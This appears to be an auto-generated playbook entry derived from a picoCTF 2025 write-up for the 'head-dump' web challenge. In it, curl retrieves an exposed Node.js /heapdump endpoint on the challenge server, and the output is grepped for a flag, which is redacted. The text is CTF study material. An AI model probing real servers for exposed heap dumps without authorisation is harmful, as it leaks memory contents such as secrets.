# head-dump

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5631E4E56690F44E`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2025/Web_Exploitation/head-dump.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2025/Web_Exploitation/head-dump.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** easy

## Description

Challenge link: https://learn.cylabacademy.org/library/476

## Concept

Challenge link: https://learn.cylabacademy.org/library/476

## Objective

Reproduce the documented solution for head-dump and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Access the endpoint
- Get the flag

## Tools

curl, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/476

**Expected:** Level: Easy
Points: 50
Tags: Web Exploitation, picoCTF 2025, browser_webshell_solvable
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: Prince Niyonshuti N.

Description:
Welcome to the challenge! In this challenge, you will explore a web application and 
find an endpoint that exposes a file containing a hidden flag.

The application is a simple blog website where you can read articles about various 
topics, including an article about API Documentation. Your goal is to explore the 
application and find the endpoint that generates files holding the server’s memory, 
where a secret flag is hidden.
The website is running picoCTF News.

Hints:
1. Explore backend development with us
2. The head was dumped.

### analysis: Access the endpoint

We can use curl to access the /headdump endoint

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2025/Web_Exploitation/head-dump]
└─$ curl http://verbal-sleep.picoctf.net:55492/heapdump   
{"snapshot":{"meta":{"node_fields":["type","name","id","self_size","edge_count","trace_node_id"],"node_types":[["hidden","array","string","object","code","closure","regexp","number","native","synthetic","concatenated string","sliced string","symbol","bigint"],"string","number","number","number","number","number"],"edge_fields":["type","name_or_index","to_node"],"edge_types":[["context","element","property","internal","hidden","shortcut","weak"],"string_or_number","node"],"trace_function_info_fields":["function_id","name","script_name","script_id","line","column"],"trace_node_fields":["id","function_info_index","count","size","children"],"sample_fields":["timestamp_us","last_assigned_id"],"location_fields":["object_index","script_id","line","column"]},"node_count":92685,"edge_count":389044,"trace_function_count":0},
"nodes":[9,1,1,0,314,0
,9,2,3,0,23,0
,9,3,

### flag_recovery: Get the flag

This returns A LOT of information so let's grep for the flag. And there we have it! For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2025/Web_Exploitation/head-dump]
└─$ curl -s http://verbal-sleep.picoctf.net:55492/heapdump | grep -oE '<REDACTED_FLAG>'
<REDACTED_FLAG>
```

**Expected:** returns A LOT of information so let's grep for the flag.

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2025/Web_Exploitation/head-dump.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2025/Web_Exploitation/head-dump.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
